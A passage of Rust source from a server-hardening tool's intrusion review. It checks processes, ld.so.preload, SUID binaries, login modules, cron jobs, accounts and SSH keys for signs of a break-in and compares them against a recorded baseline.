        let mut details: Vec<String> = Vec::new();
        if v.level > Level::Info {
            if !why.is_empty() {
                details.push(color::gray(why));
            }
            details.extend(list.iter().take(5).map(|(p, v)| {
                let service = service_of(&p.cgroup).map(|s| format!(", part of {}", s)).unwrap_or_default();
                color::gray(&format!("process {}: {}{}", p.pid, shown(&v.path), service))
            }));
            details.push(look_at_program(p.pid));
        }
        let finding = match v.level {
            Level::Fail => sys::fail(format!("{}:{}", kind, name), message).about(&about),
            Level::Warn => sys::warn(format!("{}:{}", kind, name), message).about(&about),
            _ if v.kind.is_empty() => sys::info(message),
            _ => sys::info(format!("{}: normal while something is being installed; look again later", message)),
        };
        findings.push(finding.with_details(details));
    }
    for (kind, (level, n)) in more {
        let what = match kind.as_str() {
            "miner" => "compute coins",
            "poses-as-kernel" => "pose as the kernel",
            "runs-from-memory" => "run from memory, without a file on the disk",
            "runs-hidden" => "are hidden in a folder of the system",
            "runs-deleted" => "run although their file was deleted",
            _ => "run from a folder where every account may write",
        };
        let finding = Finding::new(level, format!("{} more programs {}", n, what));
        findings.push(if level > Level::Info { finding.named(format!("many-programs:{}", kind)) } else { finding });
    }
    findings.sort_by_key(|x| std::cmp::Reverse(x.level));
    let running = s.processes.iter().filter(|p| !p.kernel).count();
    let unseen = s.processes.iter().filter(|p| p.unseen).count();
    if unseen > 0 {
        f.push(sys::unchecked(format!(
            "{} of the {} programs that run can't be looked at: in a container, not even root may see where those of other accounts are",
            unseen, running
        )));
    } else if quiet && running > 0 && !s.gaps.contains(&PROGRAMS) {
        f.push(sys::ok(format!(
            "no program runs from /tmp, from RAM or from a deleted file, and none poses as the kernel ({} looked at)",
            running
        )));
    }
    f.extend(findings);
    if !gone.is_empty() {
        let names: Vec<String> = gone.into_iter().collect();
        f.push(sys::info(format!(
            "still running although the program file is gone: {} (normal after an update or a removal, until it is restarted)",
            some_of(&names, 5)
        )));
    }
}

/// Monitoring agents that load a library into every program on purpose, and that come without a Debian package.
const KNOWN_LIBRARIES: &[(&str, &str)] = &[
    ("/liboneagentproc.so", "Dynatrace"),
    ("/opt/datadog", "Datadog"),
    ("/opt/instana", "Instana"),
    ("/libsnoopy.so", "snoopy, which logs commands"),
];

const HIDES_ITSELF: &str = "a library that hides itself hides programs and files too: that is what an intruder needs it for";

fn review_preload(s: &IntrusionState, f: &mut Vec<Finding>) {
    if s.preload_hidden {
        let names: Vec<String> = s.preload.iter().flat_map(|text| libraries(text)).map(|lib| printable(lib, 120)).collect();
        let text = match names.is_empty() {
            true => format!("{} is there, but ls and the other tools of this server do not show it", PRELOAD),
            false => format!("{} loads {} into every program, and cat and ls of this server do not show that", PRELOAD, some_of(&names, 3)),
        };
        return f.push(sys::fail("hidden-preload", text).with_details(vec![color::gray(HIDES_ITSELF)]));
    }
    let file = s.files.iter().find(|x| x.path == PRELOAD);
    let read = file.map(|x| x.content.as_str());
    let Some(content) = read.filter(|text| !libraries(text).is_empty()).or(s.preload.as_deref()).or(read) else {
        return;
    };
    let list = libraries(content);
    let recorded = s.baseline.known().and_then(|b| b.files.get(PRELOAD));
    let same = recorded.is_some_and(|old| *old == line_sums(Area::Preload, content).into_iter().map(|(_, sum)| sum).collect::<Vec<_>>());
    if list.is_empty() {
        return f.push(sys::ok(format!("no library is forced into every program ({})", PRELOAD)));
    }
    for lib in list {
        let name = printable(lib, 120);
        let content = s.library_sum(lib);
        let same_content = content == s.libraries.get(lib).and_then(|file| s.baseline.known()?.libraries.get_key_value(file));
        if let Some(who) = s.library_from(lib) {
            f.push(sys::info(format!("{} loads {} into every program ({})", PRELOAD, name, who)));
        } else if same && same_content {
            f.push(sys::info(format!("{} loads {} into every program, as recorded in the baseline", PRELOAD, name)));
        } else {
            let changed = match file {
                _ if same => " (another file than the one in the baseline)".to_string(),
                Some(x) => format!(" (changed {})", x.date),
                None => String::new(),
            };
            let text = format!("{} loads {} into every program that starts{}", PRELOAD, name, changed);
            let finding = sys::fail(format!("preload:{}", name), text).with_details(vec![
                color::gray("this is how an intruder hides programs and files from ps and ls, and reads passwords"),
                color::gray(&format!("a monitoring agent can do this too: if you installed one, accept it with {} update", CMD)),
            ]);
            // another library at this place is news
            f.push(content.iter().fold(finding, |finding, (_, sum)| finding.about(sum)));
        }
    }
}

/// A library that a job, a service or a login script forces into its programs, and that is not the one of the baseline.
fn review_libraries(s: &IntrusionState, f: &mut Vec<Finding>) {
    let Some(old) = s.baseline.known() else {
        return;
    };
    let everywhere = s.files.iter().find(|x| x.path == PRELOAD).map(|x| x.content.as_str()).or(s.preload.as_deref()).unwrap_or_default();
    let everywhere: Vec<&String> = libraries(everywhere).into_iter().filter_map(|lib| s.libraries.get(lib)).collect();
    for (file, sum) in s.library_sums.iter().filter(|(file, _)| !everywhere.contains(file)) {
        if old.libraries.get(file).is_some_and(|before| before != sum) {
            let text = format!("the library {}, which is forced into programs, is another one than in the baseline", shown(file));
            f.push(sys::warn(format!("changed-library:{}", shown(file)), text).about(sum).with_details(look_at("ls -l", file)));
        }
    }
}

fn review_special(s: &IntrusionState, f: &mut Vec<Finding>) {
    let recorded = |p: &Special| s.baseline.known().and_then(|b| b.programs.get(&p.path));
    let list = || s.special.iter().filter(|p| !p.mode.is_empty());
    // a folder with its own su, mount, passwd …: a chroot, or the root folder of a container
    let mut copies: BTreeMap<&str, usize> = BTreeMap::new();
    for copy in list().filter(|p| s.packages.owner(&p.path).is_none()).filter_map(|p| system_copy(&p.path)) {
        *copies.entry(copy).or_default() += 1;
    }
    copies.retain(|_, n| *n >= 3);
    let new_rights: BTreeSet<&str> = s.new_rights().iter().map(|p| p.path.as_str()).collect();
    let mut brought: Vec<String> = Vec::new();
    let mut open = false;
    for p in list() {
        let path = shown(&p.path);
        let rights = p.lends();
        let fix = sys::sudo(&format!("chmod {} {}", if p.suid() { "u-s" } else { "g-s" }, util::shell_single_quote(&p.path)));
        // a name with characters that a terminal swallows: the command would not be what is shown
        let fix = (path == p.path).then_some(fix);
        // accepted as it is now: another program at this place, or more rights, are news
        let named = |level: Level, message: String| {
            let finding = Finding::new(level, message).named(format!("suid:{}", path));
            if p.sha256.is_empty() { finding } else { finding.about(&p.record()) }
        };
        let badly = |message: String, detail: String| {
            let finding = named(Level::Fail, message).with_details(vec![color::gray(&detail)]);
            fix.iter().fold(finding, |finding, fix| finding.with_fix(fix))
        };
        if p.suid() && gives_root(&p.path) {
            open = true;
            f.push(badly(
                format!("{} has the SUID bit: with it, everybody on this server can become root", path),
                format!("no package ships it like that (changed {})", p.date),
            ));
            continue;
        }
        if let Some(package) = s.packages.owner(&p.path) {
            if new_rights.contains(p.path.as_str()) && s.came_with_package(p) {
                brought.push(format!("{} ({})", path, package));
            } else if new_rights.contains(p.path.as_str()) {
                open = true;
                let text = format!(
                    "{} runs with the rights of {} for everybody who starts it, which it did not when the baseline was recorded",
                    path, rights
                );
                let mut details = vec![
                    color::gray(&format!("changed {}, when apt was not at work on its package {}: a back door for later", p.date, package)),
                    color::gray(&format!(
                        "looks like this. Fine if you did it (chmod, dpkg-statoverride): then record it with {} update",
                        CMD
                    )),
                ];
                details.extend(fix.map(|fix| format!("{} {}", color::gray("else take the right away:"), color::cyan(&fix))));
                f.push(sys::warn(format!("suid-bit:{}", path), text).about(&p.rights()).with_details(details));
            }
            continue;
        }
        if matches!(base(&p.path), "chrome-sandbox" | "chrome_sandbox") && !in_temp(&p.path) {
            f.push(sys::info(format!("{} runs as root (SUID): the sandbox of a browser needs that", path)));
            continue;
        }
        if in_temp(&p.path) || is_hidden(&p.path) || below(&p.path, "/var/www") {
            open = true;
            f.push(badly(
                format!("{} runs with the rights of {} for everybody who starts it, and it lies in an odd place", path, rights),
                format!("no package brought it (changed {}): a back door for later looks like this", p.date),
            ));
            continue;
        }
        if system_copy(&p.path).is_some_and(|copy| copies.contains_key(copy)) || s.is_recorded(p) {
            continue;
        }
        open = true;
        let since = if recorded(p).is_some() { " and changed since the baseline" } else { "" };
        let mut details =
            vec![color::gray(&format!("fine if you installed it by hand (changed {}): then record it with {} update", p.date, CMD))];
        details.extend(fix.map(|fix| format!("{} {}", color::gray("else take the right away:"), color::cyan(&fix))));
        let text = format!("{} runs with the rights of {} for everybody who starts it, belongs to no package{}", path, rights, since);
        f.push(named(Level::Warn, text).with_details(details));
    }
    if !brought.is_empty() {
        f.push(sys::info(format!(
            "new since the baseline, as packages brought them: programs with root's rights {}",
            some_of(&brought, 5)
        )));
    }
    if !copies.is_empty() {
        let list: Vec<String> = copies.keys().map(|c| shown(c)).collect();
        f.push(sys::info(format!("looks like a copy of a whole system, its SUID programs were not checked: {}", some_of(&list, 5))));
    }
    if s.unsearched.iter().any(|x| is_likely(x)) {
        return f.push(sys::unchecked(format!(
            "the search for programs with root's rights (SUID) did not get to the end of {}: run the review again, the second time is faster",
            some_of(&s.unsearched, 6)
        )));
    }
    if !open {
        let count = list().filter(|p| s.packages.owner(&p.path).is_some()).count();
        let known = list().filter(|p| s.packages.owner(&p.path).is_none() && recorded(p).is_some()).count();
        let known = if known > 0 { format!(", {} in the baseline", known) } else { String::new() };
        f.push(sys::ok(format!("every program with root's rights for everybody (SUID) is a known one ({} from packages{})", count, known)));
    }
    if !s.unsearched.is_empty() {
        f.push(sys::info(format!("not searched to the end for SUID programs: {}", some_of(&s.unsearched, 6))));
    }
}

/// The login programs and modules, against the packages' checksums.
fn review_login_programs(s: &IntrusionState, f: &mut Vec<Finding>) {
    let changed: Vec<(&String, &String)> =
        s.login_programs.iter().filter(|(p, md5)| s.packages.is_original(p, md5) == Some(false)).collect();
    for (path, md5) in &changed {
        let package = s.packages.owner(path).unwrap_or_default();
        f.push(
            sys::fail(format!("changed-program:{}", path), format!("{} is not the file that its package {} installed", path, package))
                .about(md5)
                .with_details(vec![
                    color::gray("a changed login program or system tool is how an intruder stays in, reads passwords and hides"),
                    color::gray(&format!(
                        "fine only if you replaced it yourself; compare the whole package: {}",
                        sys::sudo(&format!("dpkg --verify {}", package))
                    )),
                ]),
        );
    }
    let foreign: Vec<&Special> = s.own_programs().filter(|p| p.mode.is_empty() && !s.is_recorded(p)).collect();
    for p in &foreign {
        f.push(
            sys::warn(
                format!("login-module:{}", shown(base(&p.path))),
                format!("the login module {} belongs to no package", shown(&p.path)),
            )
            .about(&p.record())
            .with_details(vec![
                color::gray("modules like this see every password that is typed at a login"),
                color::gray(&format!("fine if you installed it by hand: then record it with {} update", CMD)),
            ]),
        );
    }
    let checked = s.login_programs.iter().filter(|(p, md5)| s.packages.is_original(p, md5).is_some()).count();
    if changed.is_empty() && foreign.is_empty() && checked > 0 && !s.gaps.contains(&SUMS) {
        f.push(sys::ok(format!(
            "sshd, sudo, the login modules (PAM) and the basic tools are as their packages installed them ({} files)",
            checked
        )));
    }
}

/// A file that starts something, with what is suspicious in it.
struct Job<'a> {
    path: &'a str,
    /// What it is, or who starts it.
    what: String,
    signs: Vec<Sign>,
    /// Who can write it, besides root.
    account: Option<&'a str>,
    sums: String,
}

/// The lines of a file that count: a finding about it is about these.
fn joined_sums(area: Area, text: &str) -> String {
    line_sums(area, text).into_iter().map(|(_, sum)| sum).collect::<Vec<_>>().join("\n")
}

fn review_jobs(s: &IntrusionState, f: &mut Vec<Finding>) {
    let own = s.own_files();
    let recorded = |file: &File, area: Area| {
        let now: Vec<String> = line_sums(area, &file.content).into_iter().map(|(_, sum)| sum).collect();
        s.baseline.known().and_then(|b| b.files.get(&file.path)).is_some_and(|old| *old == now)
    };
    let mut found: Vec<Job> = Vec::new();
    for (file, area) in &own {
        let mut list = s.signs_of(file, *area);
        // somebody's own login script, or something the owner has recorded: only what is never fine
        let recorded = recorded(file, *area);
        let shown = |sign: &Sign| !recorded && (*area != Area::Home || matches!(sign.what, LOADS_FOREIGN_LIBRARY | TOO_DEEP));
        list.retain(|sign| sign.level == Level::Fail || shown(sign));
        let what = format!("{}, changed {}", area.label(), file.date);
        found.push(Job { path: &file.path, what, signs: list, account: s.account_of(&file.path), sums: joined_sums(*area, &file.content) });
    }
    for (job, script, text) in &s.scripts {
        if own.iter().any(|(file, _)| file.path == *job) && !found.iter().any(|known| known.path == script) {
            let mut list = signs_in_script(script, text);
            list.retain(|sign| sign.level == Level::Fail || sign.what == TOO_DEEP);
            let what = format!("a script that {} starts", shown(job));
            found.push(Job { path: script, what, signs: list, account: s.account_of(job), sums: joined_sums(Area::Boot, text) });
        }
    }
    let cut: Vec<String> = s.scripts.iter().filter(|(.., text)| text.len() >= SCRIPT_AT_MOST).map(|(_, script, _)| shown(script)).collect();
    if !cut.is_empty() {
        let text = format!("of scripts longer than {} KB only the start was read", SCRIPT_AT_MOST >> 10);
        f.push(sys::unchecked(format!("{}: {}", text, some_of(&cut, 5))));
    }
    let read = found.len();
    found.retain(|job| !job.signs.is_empty());
    let mut room = PerAccount::default();
    for path in s.too_long.iter().filter(|path| room.has_room(s.account_of(path))) {
        let why = match s.key_files.contains_key(path) {
            true => "is longer than 8 MB, so sq did not read the keys in it",
            false => "is far longer than a file of its kind needs to be, so sq did not read it",
        };
        let text = format!("{} {}", shown(path), why);
        f.push(sys::warn(format!("too-long:{}", shown(path)), text).with_details(look_at("head -c 2000", path)));
    }
    f.extend(room.rest("many-long-files", "files that are too long to read them"));
    for path in s.odd_names.iter().take(SHOWN) {
        let text = format!("{} has a line break in its name, or something that is no text: sq does not read it", shown(path));
        let folder = path.rsplit_once('/').map_or("/", |(folder, _)| folder);
        let look = [vec![color::gray("no package makes such a file")], look_at("ls -la", folder)].concat();
        f.push(sys::warn(format!("odd-name:{}", shown(path)), text).with_details(look));
    }
    let gap = [ACCOUNTS, FILES, SCRIPTS].iter().any(|gap| s.gaps.contains(gap));
    let whole = !gap && s.unread.is_empty() && s.too_long.is_empty() && s.odd_names.is_empty();
    if found.is_empty() && whole {
        f.push(sys::ok(format!(
            "nothing suspicious in cron jobs, services and login scripts ({} outside the packages read)",
            plural(read, "file", "files")
        )));
    }
    found.sort_by_key(|job| std::cmp::Reverse(job.signs.iter().map(|s| s.level).max()));
    let mut room = PerAccount::default();
    for Job { path, what, signs: list, account, sums } in found {
        let Some(worst) = list.iter().max_by_key(|x| x.level).filter(|_| room.has_room(account)) else {
            continue;
        };
        let message = format!("{} {} ({})", shown(path), worst.what, worst.lines());
        let mut details = vec![color::gray(&what)];
        details.extend(list.iter().filter(|x| *x != worst).map(|x| color::gray(&format!("{}: it {}", x.lines(), x.what))));
        let numbers: Vec<String> = list.iter().map(Sign::range).collect();
        details.extend(look_at(&format!("sed -n '{}'", numbers.join(";")), path));
        // two names: who accepts the first has not accepted the second
        let finding = match worst.level {
            Level::Fail => sys::fail(format!("dangerous-job:{}", shown(path)), message),
            _ => sys::warn(format!("suspicious-job:{}", shown(path)), message),
        };
        f.push(finding.about(&sums).with_details(details));
    }
    f.extend(room.rest("many-jobs", "jobs and login scripts with suspicious commands"));
}

/// What is different from the baseline: findings, and what is gone.
fn changes(old: &Snapshot, s: &IntrusionState) -> (Vec<Finding>, Vec<String>) {
    let now = s.snapshot();
    let mut f: Vec<Finding> = Vec::new();
    let mut gone: Vec<String> = Vec::new();
    account_changes(old, &now, s, &mut f, &mut gone);
    key_changes(old, &now, s, &mut f, &mut gone);
    file_changes(old, &now, s, &mut f, &mut gone);
    let searched = |p: &&String| !s.unsearched.iter().any(|u| below(p, u));
    gone.extend(old.programs.keys().filter(|p| !now.programs.contains_key(*p)).filter(searched).map(|p| shown(p)));
    f.sort_by_key(|x| std::cmp::Reverse(x.level));
    (f, gone)
}

fn account_changes(old: &Snapshot, now: &Snapshot, s: &IntrusionState, f: &mut Vec<Finding>, gone: &mut Vec<String>) {
    let mut from_packages: Vec<String> = Vec::new();
    for (name, a) in &now.accounts {
        let before = old.accounts.get(name);
        let shown = printable(name, 40);
        // who accepts it has accepted what the account may do now
        let about = format!("{} {} {}", a.uid, a.login, a.password);
        if a.uid == 0 && before.is_none_or(|b| b.uid != 0) {
            f.push(
                sys::fail(
                    format!("new-root-account:{}", shown),
                    format!("the account {} has the same rights as root (uid 0), and is new since the baseline", shown),
                )
                .about(&about)
                .with_details(vec![color::gray("a server needs one account with uid 0: root. A second one is a back door")]),
            );
            continue;
        }
        match before {
            None if (a.login && (1_000..60_000).contains(&a.uid)) || a.password => {
                let password = if a.password { "with a password" } else { "without a password" };
                let text = format!("new account {} (uid {}, {})", shown, a.uid, password);
                f.push(sys::warn(format!("new-account:{}", shown), text).about(&about));
            }
            // a database or a tool that came as a package brings an account that can't log in from outside
            None if a.login => from_packages.push(shown),
            None => {}
            Some(b) => {
                let mut what: Vec<&str> = Vec::new();
                what.extend((a.login && !b.login).then_some("can log in now (it got a login shell)"));
                what.extend((a.password && !b.password).then_some("has a password now"));
                if !what.is_empty() {
                    let text = format!("the account {} {}", shown, what.join(" and "));
                    f.push(sys::warn(format!("changed-account:{}", shown), text).about(&about));
                }
            }
        }
    }
    gone.extend(
        old.accounts
            .iter()
            .filter(|(name, a)| (a.login || a.uid == 0) && !now.accounts.contains_key(*name))
            .map(|(name, _)| format!("the account {}", name)),
    );
    if !from_packages.is_empty() {
        f.push(sys::info(format!("new accounts of services, without a password: {}", some_of(&from_packages, 6))));
    }
    let none = BTreeSet::new();
    for (group, members) in &now.members {
        let before = old.members.get(group).unwrap_or(&none);
        for user in members.difference(before) {
            let user = printable(user, 40);
            // root itself, and an account whose own finding says more
            if s.uid_of(&user) == Some(0) {
                continue;
            }
            f.push(sys::warn(
                format!("new-member:{}:{}", group, user),
                format!("{} is new in the group {} ({})", user, group, group_gives(group)),
            ));
        }
    }
    for (group, members) in &old.members {
        let left = now.members.get(group).unwrap_or(&none);
        gone.extend(
            members.difference(left).filter(|u| now.accounts.contains_key(*u)).map(|user| format!("{} in the group {}", user, group)),
        );
    }
}

fn group_gives(group: &str) -> &'static str {
    match group {
        "docker" => "can start a container that is root on this server",
        "root" => "can reach files of root",
        // a group that a sudo rule names gives what that rule says
        _ => users::ROOT_GROUPS.iter().find(|(name, _)| *name == group).map_or("gives sudo", |(_, what)| *what),
    }
}

/// So many new keys of one account get a line each; the rest is one more line.
const KEYS_SHOWN: usize = 20;

fn key_changes(old: &Snapshot, now: &Snapshot, s: &IntrusionState, f: &mut Vec<Finding>, gone: &mut Vec<String>) {
    type Known<'a> = BTreeMap<(&'a str, &'a str), Vec<&'a str>>;
    let mut before: Known = BTreeMap::new();
    for k in &old.keys {
        before.entry((&k.account, &k.fingerprint)).or_default().push(&k.options);
    }
    let mut new: BTreeMap<&str, usize> = BTreeMap::new();
    for key in &now.keys {
        let known = before.get(&(key.account.as_str(), key.fingerprint.as_str()));
        if known.is_some_and(|options| options.contains(&key.options.as_str())) {
            continue;
        }
        let id = format!("{}:{}", printable(&key.account, 40), key.fingerprint);
        let when = format!("file changed {}", s.date(&key.path));
        if known.is_some() {
            let text = format!("the limits of a key in {} changed: {}", shown(&key.path), key.label());
            let detail = format!("what stands in front of the key (from=, command=, …) is different; {}", when);
            f.push(sys::warn(format!("changed-key:{}", id), text).about(&key.options).with_details(vec![color::gray(&detail)]));
            continue;
        }
        let count = new.entry(&key.account).or_default();
        *count += 1;
        if *count <= KEYS_SHOWN {
            let text = format!("new key in {}: {} ({})", shown(&key.path), key.label(), when);
            let level = if s.uid_of(&key.account) == Some(0) { Level::Fail } else { Level::Warn };
            // the same key without its limits (`from=`, `command=`) is another matter
            f.push(Finding::new(level, text).named(format!("new-key:{}", id)).about(&key.options));
        }
    }
    for (account, more) in new.into_iter().filter(|(_, n)| *n > KEYS_SHOWN).map(|(a, n)| (printable(a, 40), n - KEYS_SHOWN)) {
        f.push(sys::warn(format!("many-new-keys:{}", account), format!("{} has {} more new keys", account, more)));
    }
    for (path, lines) in &s.keys().odd {
        let known = old.odd_key_lines.get(path);
        let new: Vec<_> = lines.iter().filter(|(_, sum)| !known.is_some_and(|known| known.contains(sum))).collect();
        if new.is_empty() {
            continue;
        }
        let numbers = some_of(&new.iter().map(|(n, _)| n.to_string()).collect::<Vec<_>>(), 8);
        let what = plural(new.len(), "line", "lines");
        let text =
            format!("new in {}: {} that sq can't read as a key (line {}, file changed {})", shown(path), what, numbers, s.date(path));
        let mut details = vec![color::gray("sshd passes over such a line, unless it knows a type of key that sq doesn't")];
        details.extend(look_at("cat -v", path));
        let sums: Vec<&str> = new.iter().map(|(_, sum)| sum.as_str()).collect();
        f.push(sys::warn(format!("new-key-lines:{}", shown(path)), text).about(&sums.join(" ")).with_details(details));
    }
    let short_lived: BTreeSet<String> = s.keys().short_lived.iter().map(|k| printable(&k.account, 40)).collect();
    if !short_lived.is_empty() {
        let names: Vec<String> = short_lived.into_iter().collect();
        let text = "keys that Google Cloud or DigitalOcean added for a few minutes (gcloud compute ssh, the console in the browser)";
        f.push(sys::info(format!("{}: {}", text, some_of(&names, 6))));
    }
    let still: BTreeSet<(&str, &str)> = now.keys.iter().map(|k| (k.account.as_str(), k.fingerprint.as_str())).collect();
    let left = |k: &&Key| !still.contains(&(k.account.as_str(), k.fingerprint.as_str())) && !s.is_unread(&k.path);
    gone.extend(old.keys.iter().filter(left).map(|k| format!("a key of {}: {}", printable(&k.account, 40), k.label())));
}

fn file_changes(old: &Snapshot, now: &Snapshot, s: &IntrusionState, f: &mut Vec<Finding>, gone: &mut Vec<String>) {
    let numbers = |lines: &[usize]| some_of(&lines.iter().map(|n| n.to_string()).collect::<Vec<_>>(), 8);
    let mut room = PerAccount::default();
    for (file, area) in s.own_files() {
        // /etc/ld.so.preload has a finding of its own
        if !area.is_kept() || area == Area::Preload {
            continue;
        }
        let before = old.files.get(&file.path).or_else(|| old.packaged.get(&file.path));
        let lines = line_sums(area, &file.content);
        if before.is_some_and(|b| b.len() == lines.len() && b.iter().zip(&lines).all(|(x, (_, y))| x == y))
            || (before.is_none() && lines.is_empty())
        {
            continue;
        }
        let path = shown(&file.path);
        let installed = s.installed_at(&file.date);
        let new_lines = before.map(|old| changed_lines(old, &lines).0).unwrap_or(lines.iter().map(|(n, _)| *n).collect());
        // pam-auth-update writes these when a package with a login module comes or goes
        let by_package = base(&file.path).starts_with("common-") && area == Area::Pam && !installed.is_empty();
        if by_package && s.names_only_packaged_modules(file, &new_lines) {
            f.push(sys::info(format!("{} changed together with a package ({}), on {}", path, some_of(&installed, 3), file.date)));
            continue;
        }
        if !room.has_room(s.account_of(&file.path)) {
            continue;
        }
        let mut details: Vec<String> = Vec::new();
        let finding = match before {
            None => match s.packages.owner(&file.path) {
                Some(package) => {
                    let text = format!("{} is not as its package {} brought it ({}, {})", path, package, area.label(), file.date);
                    sys::warn(format!("changed-file:{}", path), text)
                }
                None => sys::warn(format!("new-file:{}", path), format!("new file {} ({}, {})", path, area.label(), file.date)),
            },
            Some(before) => {
                let (added, left) = changed_lines(before, &lines);
                let mut what: Vec<String> = Vec::new();
                what.extend((!added.is_empty()).then(|| format!("new: line {}", numbers(&added))));
                what.extend((left > 0).then(|| format!("gone: {}", plural(left, "line", "lines"))));
                let what = if what.is_empty() { "the order of its lines is different".to_string() } else { what.join("; ") };
                details.push(color::gray(&what));
                let text = format!("{} changed since the baseline ({}, {})", path, area.label(), file.date);
                sys::warn(format!("changed-file:{}", path), text)
            }
        };
        if !installed.is_empty() {
            details.push(color::gray(&format!("apt was at work at that moment: {}", some_of(&installed, 3))));
        }
        details.extend(look_at("cat", &file.path));
        f.push(finding.about(&joined_sums(area, &file.content)).with_details(details));
    }
    f.extend(room.rest("many-new-files", "new or changed files that start something"));
    let kept = |p: &&String| Area::of(p, &s.more_sudo).is_some_and(|a| a.is_kept() && a != Area::Preload);
    let there: BTreeSet<&String> = s.files.iter().map(|f| &f.path).collect();
    let left = |p: &&String| !now.files.contains_key(*p) && !there.contains(p) && !s.is_unread(p);
    gone.extend(old.files.keys().filter(kept).filter(left).map(|p| shown(p)));
}

fn review_baseline(s: &IntrusionState, f: &mut Vec<Finding>) {
    let update = format!("{} update", CMD);
    let old = match &s.baseline {
        Baseline::Known(old) => old,
        Baseline::None => {
            return f.push(sys::info(format!(
                "no baseline yet: {} records today's keys, accounts, sudo rules, cron jobs and services; then this review says what is new",
                update
            )));
        }
        Baseline::Damaged => {
            return f.push(
                sys::warn("baseline-damaged", format!("the baseline {} can't be read: nothing to compare with", BASELINE))
                    .with_details(vec![color::gray("sq writes it in one step, so somebody or something else changed it")])
                    .with_fix(&update),
            );
        }
    };
    let (found, gone) = changes(old, s);
    let open = found.iter().any(Finding::is_open);
    f.extend(found);
    if !open && s.is_whole() {
        f.push(sys::ok(format!(
            "nothing new since the baseline of {}: SSH keys, accounts, sudo rules, cron jobs, services, login rules, SSH server",
            old.day()
        )));
    } else if !open {
        f.push(sys::info(format!("nothing new since the baseline of {}, in what could be read", old.day())));
    }
    if !gone.is_empty() {
        f.push(sys::info(format!("gone since the baseline: {}", some_of(&gone, 6))));
    }
    if open {
        f.push(sys::info(format!("was it you (or a colleague)? Then record it as normal: {}", update)));
    }
}

/// What is suspicious by itself, without a baseline.
fn review_signs(s: &IntrusionState, f: &mut Vec<Finding>) {
    review_hidden(s, f);
    review_programs(s, f);
    if !s.packages.known {
        return;
    }
    review_preload(s, f);
    if s.installing {
        return f.push(sys::unchecked(
            "a package is being installed right now, so files and checksums don't match for a moment: run the review again when it is done",
        ));
    }
    review_libraries(s, f);
    review_special(s, f);
    review_login_programs(s, f);
    review_jobs(s, f);
}

/// What could not be read. It is a warning, because it is also what somebody arranges who does not want to be found.
fn review_gaps(s: &IntrusionState, f: &mut Vec<Finding>) {
    let open = |key: String, text: String, details: Vec<String>| Finding { unchecked: true, ..sys::warn(key, text).with_details(details) };
    for (key, what) in &s.gaps {
        let text = format!("could not read everything: {}", what);
        // no dpkg, or one that keeps its lists elsewhere: nothing to look into
        f.push(if *key == PACKAGES.0 { sys::unchecked(text) } else { open(format!("not-read:{}", key), text, Vec::new()) });
    }
    /// So many accounts get a line each.
    const LINES: usize = 5;
    let accounts: Vec<String> = s.unread.iter().map(|a| printable(a, 40)).collect();
    if accounts.len() > LINES {
        let text = format!("the files of {} accounts could not be read to the end: {}", accounts.len(), some_of(&accounts, LINES));
        f.push(open("unread-files".to_string(), text, Vec::new()));
        return;
    }
    for (account, name) in s.unread.iter().zip(&accounts) {
        let why = [
            "too many, too long or too slow to read, a name that is no text, or a folder that not even root may open (one on",
            "another server, or one that this account made itself): everything else was compared without them",
        ];
        let (text, folders) = match s.people().find(|p| p.name == *account) {
            Some(p) => {
                let home = p.home.trim_end_matches('/');
                let text = format!("the login scripts, jobs, services and keys of {} could not be read to the end", name);
                (text, format!("ls -la {} {}", util::shell_single_quote(home), util::shell_single_quote(&format!("{}/.ssh", home))))
            }
            None => ("the jobs of at could not be read to the end".to_string(), format!("ls -la {}", AT_JOBS)),
        };
        let look = format!("{} {}", color::gray("look at them:"), color::cyan(&sys::sudo(&folders)));
        f.push(open(format!("unread-files:{}", name), text, why.map(color::gray).into_iter().chain([look]).collect()));
    }
}

/// Home folders that come from another server when somebody logs in.
fn review_fetched(s: &IntrusionState, f: &mut Vec<Finding>) {
    if !s.fetched.is_empty() {
        let folders: Vec<String> = s.fetched.iter().map(|p| shown(p)).collect();
        let text = "not looked at: home folders that an automounter brings from another server when somebody logs in";
        f.push(sys::unchecked(format!("{} ({})", text, some_of(&folders, 3))));
    }
}

pub fn review(s: &IntrusionState) -> Vec<Finding> {
    if !s.root {
        return vec![sys::unchecked("signs of a break-in can only be seen as root (run it without --no-sudo, or as root)")];
    }
    let mut f = Vec::new();
    review_signs(s, &mut f);
    if s.packages.known && !s.installing {
        review_baseline(s, &mut f);
    }
    review_gaps(s, &mut f);
    review_fetched(s, &mut f);
    // one piece of advice for all of them, below the last one
    if let Some(last) = f.iter_mut().rfind(|x| x.level == Level::Fail) {
        last.details.extend([
            color::gray("not yours? Then don't clean up: whoever was root can have changed anything. Cut the server off (the firewall"),
            color::gray("of the provider), keep its disk to find out what happened, and set up a new one from a backup"),
        ]);
    }
    f
}

// ---------------------------------------------------------------------------------------------------------------------
// Show
// ---------------------------------------------------------------------------------------------------------------------

pub fn render_show(s: &IntrusionState) -> String {
    let mut lines =
        vec![format!("{} {}", color::bold_green("intrusion"), color::gray("what an intruder would add or change on this server"))];
    if !s.root {
        lines.push(sys::row("", color::gray("needs root (run it without --no-sudo, or as root)")));
        return lines.join("\n");
    }
    let odd: Vec<(&Process, Verdict)> = s.processes.iter().filter_map(|p| Some((p, judge(p)?))).collect();
    let running = s.processes.iter().filter(|p| !p.kernel).count();
    let unseen = match s.processes.iter().filter(|p| p.unseen).count() {
        0 => String::new(),
        n => format!(", {} can't be looked at", n),
    };
    lines.push(sys::row("programs", format!("{} run, {} from an odd place{}", running, odd.len(), unseen)));
    lines.extend(
        s.hidden.iter().take(10).map(|(pid, name)| {
            sys::row("", format!("{} {}", shown(name), color::red(&format!("process {}: ps and ls do not show it", pid))))
        }),
    );
    lines.extend(
        odd.iter().take(10).map(|(p, v)| {
            sys::row("", format!("{} {}", v.name, color::gray(&format!("{} ({}, for {})", v.text, s.whose(p), span(p.age)))))
        }),
    );
    let preload = s.preload.as_deref().or(s.files.iter().find(|f| f.path == PRELOAD).map(|f| f.content.as_str()));
    let preload = preload.map(|text| libraries(text).join(" ")).unwrap_or_default();
    let hides = if s.preload_hidden { color::red(" hides itself from ls and cat") } else { String::new() };
    let preload = if preload.is_empty() { color::gray("empty") } else { color::yellow(&printable(&preload, 200)) };
    lines.push(sys::row("ld.so.preload", format!("{}{}", preload, hides)));
    let suid = s.special.iter().filter(|p| !p.mode.is_empty()).count();
    let own: Vec<String> = s.own_programs().map(|p| shown(&p.path)).collect();
    let all = if own.is_empty() && s.packages.known { color::gray(", all from packages") } else { String::new() };
